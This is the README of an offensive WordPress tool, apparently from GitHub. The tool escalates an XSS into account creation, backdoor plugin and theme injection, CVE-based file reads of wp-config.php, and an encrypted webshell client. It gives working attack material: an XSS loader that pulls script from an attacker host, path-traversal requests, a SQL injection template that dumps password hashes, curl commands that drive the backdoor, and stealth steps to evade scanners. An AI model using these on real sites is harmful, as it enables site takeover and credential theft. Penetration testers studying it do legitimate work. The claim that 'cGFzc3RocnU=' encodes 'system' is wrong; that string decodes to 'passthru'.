<div align="center">
  <br>
  <img src="https://github.com/nowak0x01/WPXStrike/assets/96009982/36f99c00-31f9-45fa-ab4d-746481a16de4" alt="WPXStrike" width="350">
  <br>

**Elevate a Cross-Site Scripting (XSS) to Remote Code Execution (RCE) or Privilege Escalation on WordPress**

![Version](https://img.shields.io/badge/version-1.0-blue)
![WordPress](https://img.shields.io/badge/WordPress-4.x%E2%80%937.x-21759b)
![JavaScript](https://img.shields.io/badge/JS-ES5-yellow)
![Python](https://img.shields.io/badge/Python-3.6%2B-green)

</div>

> **⚠️ LEGAL NOTICE — Use only against systems you own or are explicitly authorized to test.**
> WPXStrike is a weaponized XSS tool for security research, penetration testing and CTFs. The
> user is solely responsible for complying with all applicable laws and for obtaining written
> permission from the target owner. The authors assume no liability for misuse.

---

![3](https://github.com/nowak0x01/WPXStrike/assets/96009982/235613e8-79a7-4e66-9166-47efb5b60ceb)

## About

**WPXStrike** is a single JavaScript file that turns a **Cross-Site Scripting (XSS)** vulnerability
into **Remote Code Execution (RCE)** or **Privilege Escalation** on WordPress.

It is served from your machine, loaded through the XSS payload, and runs entirely inside the
victim's **authenticated admin session** — so every request carries the admin's cookies and appears
to come from their own browser.

Tested against WordPress **4.x / 5.x / 6.x / 7.x** (verified end-to-end on **WordPress 7.2**).
<br><br>
old video tutorial about the WPXStrike v1 (https://github.com/nowak0x01/WPXStrike)

https://github.com/nowak0x01/WPXStrike/assets/96009982/08deea5f-acd2-412c-b248-28a71b0ff96d

## Files

| File | Purpose |
|---|---|
| `WPXStrike.js` | The main payload. Config-driven; runs the selected modules in the victim's admin session and self-verifies every stage. |
| `wpx_client.py` | Encrypted client: an interactive pseudo-TTY that encrypts commands and POSTs them to any deployed backdoor. |
| `WPXStrike.php` | Standalone reference backdoor plugin using the same encrypted channel (drop it manually if you need a static webshell). |

## Features

- **Privilege Escalation** — `CreateAccount`: silently create a WordPress user (any role).
- **RCE — Plugin upload** — `UploadPlugin`: generate, upload and activate a backdoor plugin at runtime.
- **RCE — Plugin file edit** — `EditPlugin`: inject a backdoor into any plugin PHP file the editor exposes.
- **RCE — Theme file edit** — `EditTheme`: inject a backdoor into any theme PHP file.
- **Custom Exploits** — `Custom_Exploits`: registry of CVE exploits for third‑party / legacy plugins
  (Slider Revolution LFI, Duplicator file read, Simple Job Board LFI, WP File Manager RCE).
- **Run everything at once** — `Module: "All"` chains every module in sequence.
- **Encrypted command channel** — commands are encrypted (**XOR** or **AES‑128‑CBC**) before transit;
  the backdoor decrypts before executing. Base64 alone is *not* encryption.
- **Stealth** — hex-obfuscated payload, no `phpinfo()`, random payload names, request jitter,
  optional recon. See [Stealth](#stealth).
- **Self-verification** — every module verifies its own success and reports per-stage results to
  `window.__WPX_RESULT__` and an optional callback endpoint.
- **Cleanup mode** — revert every change after verification (lab-safe).

## How it works

```
┌──────────┐   serves   ┌────────────┐  loads  ┌───────────────────────────────┐
│  Your    │───────────▶│  Target WP │◀────────│  Victim browser (admin login) │
│  server  │  WPXStrike │  site      │  XSS    │  runs WPXStrike.js in the page │
└──────────┘   .js       └────────────┘         └───────────────┬───────────────┘
                                                                │ same-origin requests
                                                                │ with admin cookies
                                                ┌───────────────▼───────────────┐
                                                │ wp-admin (create user, upload  │
                                                │ plugin, edit files, exploit)   │
                                                └───────────────┬───────────────┘
                                                                ▼
                                                ┌───────────────────────────────┐
                                                │  Backdoor PHP file deployed   │
                                                │  (encrypted RCE via wpx_client)│
                                                └───────────────────────────────┘
```

1. The XSS loads `WPXStrike.js` from your server into the target page.
2. The script runs in the admin session and drives the WordPress admin UI (same-origin, authenticated).
3. Each module performs its action and self-verifies the result.
4. The RCE modules deploy an encrypted backdoor PHP file you later drive with `wpx_client.py`.

## Requirements

- **WordPress 4.x – 7.x** (admin account must be logged in when the XSS fires).
- A server to host `WPXStrike.js` (any static host; `python3 -m http.server`, `php -S`, or a CDN).
- A browser on the victim side that runs the payload (modern Chrome/Firefox).
- **Python 3.6+** for `wpx_client.py` (AES uses `pycryptodome` if installed, else the `openssl` CLI).
- For AES in the JS self-verify path: a **secure context** (`https://` or `localhost`) so WebCrypto is
  available. On plain-HTTP targets use `xor` for verification (see [Encrypted channel](#encrypted-rce-commands)).

## Installation

```bash
git clone https://github.com/nowak0x37/WPXStrike.git
cd WPXStrike
```

No build step — `WPXStrike.js` runs in the browser as-is and `wpx_client.py` is dependency-free
(optional `pycryptodome` for faster AES):

```bash
pip install pycryptodome   # optional, only for AES in the client
```

## Quick start

**1) Serve the script:**

```bash
cd WPXStrike
php -S 0.0.0.0:80 -t .        # or: python3 -m http.server 80
```

**2) Configure `CONFIG` at the top of `WPXStrike.js`:**

```js
var CONFIG = {
    Target:  "https://target.example.com/",
    Callback: "",                 // optional JSON report endpoint (empty = off)
    Module:  "CreateAccount",     // see module list below
    Cleanup: false,               // true = revert after verifying
    Username: "operator",
    Password: "j^QEkyvd7*g3xqsE",
    Email:    "user@company.net",
    Role:     "administrator",
    ...
};
```

**3) Trigger the XSS while the target is logged in as an admin:**

```
https://target.example.com/?search=<script src="//VPS/WPXStrike.js"></script>
```

The payload runs the chosen module in the admin session, then you can drive the deployed
backdoor with `wpx_client.py` (see below).

## Configuration (all in the `.js` file)

Everything is configured in the `CONFIG` object at the top of `WPXStrike.js` — there are **no**
runtime URL parameters. Edit the file, then serve it.

| Field | Default | Description |
|---|---|---|
| `Target` | `https://localhost/` | Target WordPress URL (trailing slash optional). |
| `Callback` | `""` | Optional URL that receives a JSON report per stage (collaborator / listener). |
| `Module` | `Custom_Exploits` | `CreateAccount` \| `UploadPlugin` \| `EditPlugin` \| `EditTheme` \| `Custom_Exploits` \| `All`. |
| `Cleanup` | `false` | Revert each change after it is verified. |
| `Username` | `user` | Account to create (`CreateAccount`). |
| `Password` | random | Password for the created account. |
| `Email` | `user@example.com` | Email for the created account (must be unique on the site). |
| `Role` | `administrator` | Role for the created account. |
| `FirstName` / `LastName` | `""` | Optional display names. |
| `PluginName` | `WPXStrike` | Name/folder of the generated plugin. |
| `PluginFile` | `index.php` | Main plugin file inside the generated zip. |
| `PluginDescription` | — | WordPress plugin description (disguise). |
| `PluginVersion` | `5.2` | WordPress plugin version header. |
| `File` | `""` | Target file for edits (auto-picked by version if empty). |
| `Plugin` | `""` | Plugin slug for `EditPlugin` (auto `hello.php`). |
| `Theme` | `""` | Theme slug for `EditTheme` (auto by version). |
| `Exploit` | `""` | Specific exploit `id`/`cve` for `Custom_Exploits` (empty = try all). |
| `ExploitFile` | `wp-config.php` | File read by `file-read` exploits. |
| `BackdoorParam` | `l` | POST param holding the base64 callback name (`system`). |
| `BackdoorCodeParam` | `ll` | POST param holding the base64 (encrypted) command. |
| `BackdoorCode` | `""` | Optional command run to verify RCE. |
| `BackdoorCipher` | `aes` | `plain` \| `xor` \| `aes`. |
| `BackdoorKey` | — | Shared key for `xor`/`aes` (must match `wpx_client.py`). |
| `Randomize` | `true` | Put the uploaded plugin in a random folder. |
| `Recon` | `false` | `true` = also fetch the logged-in user (noisier). |
| `Jitter` | `300` | Max random delay (ms) before each request; `0` = off. |
| `PayloadPrefix` | `""` | Prefix for the WP File Manager payload filename. |
| `Retries` | `2` | Extra attempts for the initial page fetches. |

## Modules

| Module | Target endpoint | Backdoor URL after run |
|---|---|---|
| `CreateAccount` | `wp-admin/user-new.php` | — (user created) |
| `UploadPlugin` | `wp-admin/update.php?action=upload-plugin` | `/wp-content/plugins/<PluginName>_<rand>/index.php` |
| `EditPlugin` | `wp-admin/plugin-editor.php` | `/wp-content/plugins/<File>` (e.g. `hello.php`) |
| `EditTheme` | `wp-admin/theme-editor.php` | `/wp-content/themes/<Theme>/<File>` |
| `Custom_Exploits` | third-party plugin endpoints | varies per exploit |
| `All` | runs every module in sequence | CreateAccount → UploadPlugin → EditPlugin → EditTheme → Custom_Exploits |

If `File` / `Plugin` / `Theme` are left empty, defaults are auto-selected from the detected
WordPress version (`hello.php` for plugins; `patterns/hidden-404.php` in
`twentytwentyfive` / `twentytwentythree` / `twentytwentyone` / `twentyseventeen` for themes).

### Custom Exploits (third-party plugin CVEs)

`Custom_Exploits` runs a registry of CVE exploits against vulnerable third-party / legacy plugins.
With `Exploit` empty it tries every entry (result = `success` if any succeeded); set it to a
specific `id` or `cve` to run only that one. File-read exploits read `ExploitFile`
(default `wp-config.php`) and self-verify the response (config/credentials markers).

| Exploit (`CONFIG.Exploit`) | CVE | Plugin | Type | Request |
|---|---|---|---|---|
| `cve-2014-9734` | CVE-2014-9734 | Slider Revolution < 4.2 | unauthenticated LFI | `admin-ajax.php?action=revslider_show_image&img=../wp-config.php` |
| `cve-2020-11738` | CVE-2020-11738 | Duplicator <= 1.3.26 | unauthenticated file read | `admin-ajax.php?action=duplicator_download&file=../wp-config.php` |
| `cve-2020-35749` | CVE-2020-35749 | Simple Job Board <= 2.9.3 | **authenticated** LFI | `/?post=<applicant_id>&sjb_file=../../../wp-config.php` |
| `cve-2020-25213` | CVE-2020-25213 | WP File Manager 6.0–6.8 | unauthenticated RCE | upload backdoor via `lib/php/connector.minimal.php`, execute from `lib/files/` |

The Simple Job Board exploit runs in the victim admin session: it locates a `jobpost_applicants`
post from the admin list, then abuses the resume-download handler (`download_resume` capability,
granted to admins) to read files from the uploads base dir. The WP File Manager exploit drops a
PHP payload with the same encrypted backdoor channel and verifies it (token echo + optional command);
with `Cleanup: true` the payload is removed again through the elFinder connector.

To run a single exploit set `CONFIG.Exploit = "cve-2020-35749"`; to read a different file set
`CONFIG.ExploitFile = "/etc/passwd"` (with `CONFIG.Module = "Custom_Exploits"`).

### Building your own custom exploit

Every exploit is a plain object registered with `registerExploit({ ... })` — copy a template,
fill the fields, and call `registerExploit(...)` right after the built-in registry in
`WPXStrike.js`. No other code needs to change. Run it by setting
`CONFIG.Module = "Custom_Exploits"` and `CONFIG.Exploit = "<id>"`.

Common fields:

- `id` — unique lowercase id (use as the `CONFIG.Exploit` value).
- `cve` — CVE reference (display only).
- `name` — human readable description.
- `type` — `"file-read"` \| `"rce"` \| `"custom"`.

**`file-read`** — arbitrary file disclosure. The runner tries each `traversals` prefix
(`"../"` sequences) until `verify()` passes, then logs the file size and a preview:

```js
registerExploit({
    id: "my-plugin-lfi",
    cve: "CVE-YYYY-NNNNN",
    name: "My Plugin < 1.2 authenticated LFI",
    type: "file-read",
    url: "{target}wp-admin/admin-ajax.php?action=my_plugin_read&file={traversal}{file}",
    traversals: ["../", "../../../", "../../../../"],     // optional
    verify: function (text) { return text.indexOf("SECRET_MARKER") !== -1; }, // optional
    needsPost: true,                                     // needs a plugin post id?
    postType: "jobpost_applicants"                       // post type to search
});
```

`url` can also be a function `function (target, file, postId, traversal) { return "..."; }`.

**`rce`** — drops a PHP backdoor through an elFinder-style file-write endpoint (`connector`),
executes it from `filesDir` and verifies it via the shared encrypted backdoor channel. With
`Cleanup: true` the payload is removed again through the connector:

```js
registerExploit({
    id: "my-plugin-rce",
    cve: "CVE-YYYY-NNNNN",
    name: "My Plugin < 1.2 unauthenticated RCE",
    type: "rce",
    connector: "wp-content/plugins/my-plugin/lib/php/connector.php",
    filesDir: "wp-content/plugins/my-plugin/lib/files/"
});
```

**`custom`** — full control for anything else (SSRF, SQL injection, multi-step flows, nonces,
custom payloads). `run(ctx)` must return a `Promise` resolving to `true`/`false`; `ctx` exposes
the engine helpers so you never touch the internals:

```js
registerExploit({
    id: "my-plugin-sqli",
    cve: "CVE-YYYY-NNNNN",
    name: "My Plugin < 1.2 authenticated SQL injection",
    type: "custom",
    run: function (ctx) {
        // ctx = { id, cve, name, target, file, log, get, post, upload,
        //         b64, randomString, payloadPHP, verifyBackdoor, CONFIG }
        var nonce = "";
        return ctx.get(ctx.target + "wp-admin/admin.php?page=my_plugin").then(function (r) {
            var m = r.text.match(/name="_wpnonce"[^>]*value="([^"]+)"/);
            nonce = m ? m[1] : "";
            var payload = "1' UNION SELECT user_login,user_pass FROM wp_users-- -";
            return ctx.post(ctx.target + "wp-admin/admin-ajax.php",
                "action=my_plugin_query&_wpnonce=" + encodeURIComponent(nonce) +
                "&search=" + encodeURIComponent(payload)).then(function (r2) {
                var ok = /admin/.test(r2.text);
                ctx.log("custom-exploit", ok,
                    ctx.cve + " - " + ctx.name + (ok ? " -> SQLi confirmed" : " -> no result"),
                    ok ? { cve: ctx.cve, exploit: ctx.id, preview: r2.text.slice(0, 200) } : null);
                return ok;
            });
        });
    }
});
```

`registerExploit()` validates the entry (missing `url` / `connector`+`filesDir` / `run` are
rejected with a `console.warn`) and indexes it by both `id` and `cve`, so `CONFIG.Exploit` accepts
either. An invalid definition fails fast and is skipped — it never breaks the other exploits.

## Encrypted RCE commands

Base64 alone is *encoding*, not encryption — anyone can decode the command. To keep the
command secret in transit, set a cipher + key; the backdoor PHP decrypts before executing:

```js
BackdoorCipher: "aes",      // "plain" | "xor" | "aes"
BackdoorKey: "your-secret-key",
```

- `xor` — command XOR key, then base64. Dependency-free, works on any PHP build.
- `aes` — AES-128-CBC, random IV prepended, then base64. Requires PHP `openssl` (standard on
  official images). The JS self-verify path uses WebCrypto, which needs a **secure context**
  (`https:` / `localhost`); on plain-HTTP targets use `xor` for the built-in verification and
  AES for manual requests.

Manual request examples — the backdoor defaults are `l` (base64 callback name) and
`ll` (base64/encrypted command), and `base64("system")` is `cGFzc3RocnU=`.
Base64 output can contain `+`/`/`, so URL-encode it (`curl --data-urlencode` does this for you):

```bash
# plain (base64 only): run `id; hostname; uname -a`
curl -d "l=cGFzc3RocnU=&ll=aWQ7aG9zdG5hbWU7dW5hbWUgLWE=" https://target/wp-content/plugins/hello.php

# xor
PAY=$(python3 -c "import base64,sys; k=b'your-secret-key'; print(base64.b64encode(bytes(c ^ k[i%len(k)] for i,c in enumerate(b'id;hostname'))).decode())")
curl --data-urlencode "l=cGFzc3RocnU=" --data-urlencode "ll=$PAY" https://target/wp-content/plugins/hello.php

# aes (iv + ciphertext, both raw bytes, then base64)
PAY=$(python3 - <<'PY'
import base64, hashlib, os, subprocess
key = hashlib.sha256(b"your-secret-key").digest()[:16]
iv = os.urandom(16)
ct = subprocess.run(["openssl", "enc", "-aes-128-cbc", "-K", key.hex(), "-iv", iv.hex()],
                    input=b"id;hostname", capture_output=True).stdout
print(base64.b64encode(iv + ct).decode())
PY
)
curl --data-urlencode "l=cGFzc3RocnU=" --data-urlencode "ll=$PAY" https://target/wp-content/plugins/hello.php
```

> **Note:** the cipher and key are embedded in the injected PHP payload (and in the standalone
> `WPXStrike.php`), so the server-side file itself contains them. This protects the command in
> transit (WAF/logs), **not** against server-side file disclosure.

## Triggering the backdoor

The injected backdoor accepts two POST parameters (names configurable via `BackdoorParam` /
`BackdoorCodeParam`, defaults `l` / `ll`):

```bash
# reachability / RCE check (encrypted `echo <token>` echoes the token back)
curl --data-urlencode "l=cGFzc3RocnU=" --data-urlencode "ll=<encrypted echo-token command>" https://target/wp-content/plugins/hello.php

# command execution (base64 callback + base64 code)
curl -d "l=cGFzc3RocnU=&ll=aWQ7aG9zdG5hbWU7dW5hbWUgLWE=" https://target/wp-content/plugins/hello.php
```

For a ready-made reachability check, use `wpx_client.py --check`.

## Encrypted client (`wpx_client.py`)

`wpx_client.py` connects to the encrypted backdoor and behaves like a TTY: type raw commands,
they are encrypted (XOR/AES/plain) and sent to the PHP file, and the server output is printed.

The working directory is tracked by the client (the backdoor is stateless, so each request would
otherwise start in a fresh process): `cd` is handled locally, every other command runs as
`cd <cwd> && <command>`, and the prompt shows the current directory (`~` = where you started).
`cd` alone returns to `~`; `cd -` jumps back to the previous directory.

```bash
# interactive shell
python3 wpx_client.py --url https://target/wp-content/plugins/hello.php --cipher aes --key 'your-secret-key'

# one-shot command
python3 wpx_client.py --url https://target/wp-content/plugins/hello.php --cipher xor --key 'secret' -c "id; uname -a"

# reachability check (encrypted token echo)
python3 wpx_client.py --url https://target/wp-content/plugins/hello.php --cipher aes --key 'secret' --check

# self-signed / lab HTTPS targets (skip TLS verification)
python3 wpx_client.py --url https://localhost/... --cipher aes --key 'secret' --insecure
```

Interactive extras: `help`, `exit`, persistent `cd` (see above), and `! <command>` to run something
on *your* machine. AES uses pycryptodome when available, otherwise the `openssl` CLI — no other
dependencies. Defaults match the backdoor: `--param l --code-param ll --callback system`.

Full client options:

```
--url URL            backdoor PHP URL (required)
--cipher CIPHER      plain | xor | aes (default: plain)
--key KEY            shared key (required for xor/aes)
--param NAME         callback param name (default: l)
--code-param NAME    command param name (default: ll)
--callback NAME      PHP callback to execute (default: system)
-c/--command CMD     send one command, print output, exit
--check              verify backdoor reachability (token echo), then exit
--timeout SECONDS    HTTP timeout (default: 15)
-k/--insecure        skip TLS cert verification (self-signed lab targets)
```

## Results

After a run, `window.__WPX_RESULT__` holds the full per-stage log:

```json
{
  "module": "All",
  "version": "7.2",
  "result": "success",
  "stages": [
    { "stage": "create-account",     "ok": true, "message": "User created: operator" },
    { "stage": "activate-plugin",    "ok": true, "message": "Plugin activated: ..." },
    { "stage": "backdoor",           "ok": true, "message": "Backdoor reachable (token echo)" },
    { "stage": "backdoor-rce",       "ok": true, "message": "Command executed", "data": "uid=33(www-data) ..." }
  ]
}
```

If `Callback` is set, a JSON report with the same fields is POSTed for every stage, including a
`User` object describing the logged-in session (the admin whose browser runs the payload): `ID`,
`Username`, `DisplayName`, `Email`, `Roles` and `Capabilities` (sourced from the REST API
`users/me` in edit context, with a `profile.php` fallback when `Recon: true`).

## Cleanup mode

`Cleanup: true` reverts the operation after it is verified:

- `CreateAccount` — deletes the created user (reassigns content to the acting admin).
- `UploadPlugin` — deactivates and deletes the uploaded plugin.
- `EditPlugin` / `EditTheme` — restores the original file content captured before the injection.
- `Custom_Exploits` — deletes the payload uploaded by the WP File Manager RCE exploit.

## Stealth

Measures built in to reduce the tool's footprint:

- **No `phpinfo()`.** Verification uses an encrypted `echo <token>` command and checks the token
  echoes back, removing the phpinfo fingerprint that WAFs/scanners flag.
- **Obfuscated backdoor payload.** `payloadPHP()` emits the injected PHP with keyword function
  names hex-escaped (`base64_decode` → `"\x62\x61..."`) and short, innocuous variable names, so
  signature scanners don't match `base64_decode`, `openssl_decrypt`, `system`, etc.
  `WPXStrike.php` uses the same scheme.
- **Recon off by default.** `Recon: false` skips the `profile.php` + REST `users/me` calls.
- **Request jitter.** `Jitter: 300` adds a random 0–300ms delay before each request so the run
  doesn't fire a hard-to-miss burst of admin actions.
- **Neutral payload filename.** The WP File Manager payload no longer uses the `wpx_` prefix;
  the name is random letters (`PayloadPrefix` to pin a custom prefix).

**Stealth limits:** the key is embedded in the backdoor file, restored files can leave timestamp
traces, and server/audit logs are **not** cleaned by `Cleanup`.

## Tested / Verified

Verified end-to-end in a Docker lab on WordPress 7.2:

- `CreateAccount` — user created.
- `UploadPlugin` — backdoor plugin uploaded, activated, RCE confirmed.
- `EditPlugin` / `EditTheme` — backdoor injected into plugin/theme files, RCE confirmed.
- `Custom_Exploits` — RevSlider LFI, Duplicator file read, Simple Job Board LFI and
  WP File Manager RCE all returned `wp-config.php` / dropped a working backdoor.
- `Module: "All"` — all of the above in a single run (`result: success`).
- `wpx_client.py` — interactive and one-shot RCE against every deployed backdoor.

## Notes & limitations

- **Akismet**: editing `akismet/index.php` "succeeds" but the backdoor cannot be triggered because
  the plugin ships an `.htaccess` that returns `403 Forbidden` for direct file access. Use
  `hello.php` instead.
- The uploaded plugin is generated at runtime (no embedded zip): plugin name, main file,
  description, backdoor parameter names and the destination folder (randomized by default) are all
  configurable.
- `UploadPlugin` needs a writable `wp-content/uploads` on the target (a common container/permission
  gotcha).
- `WPXStrike.php` is a standalone reference plugin with the same encrypted backdoor behavior.

## Contributing

PRs are welcome. If you add an exploit, register it via `registerExploit({ ... })` so it shows up
in the CVE table, and mention it in the README.

## License

All rights reserved — no license is granted. Use at your own risk and only against systems you are
authorized to test. Contact the author for permission before redistributing or incorporating this
code in commercial projects.
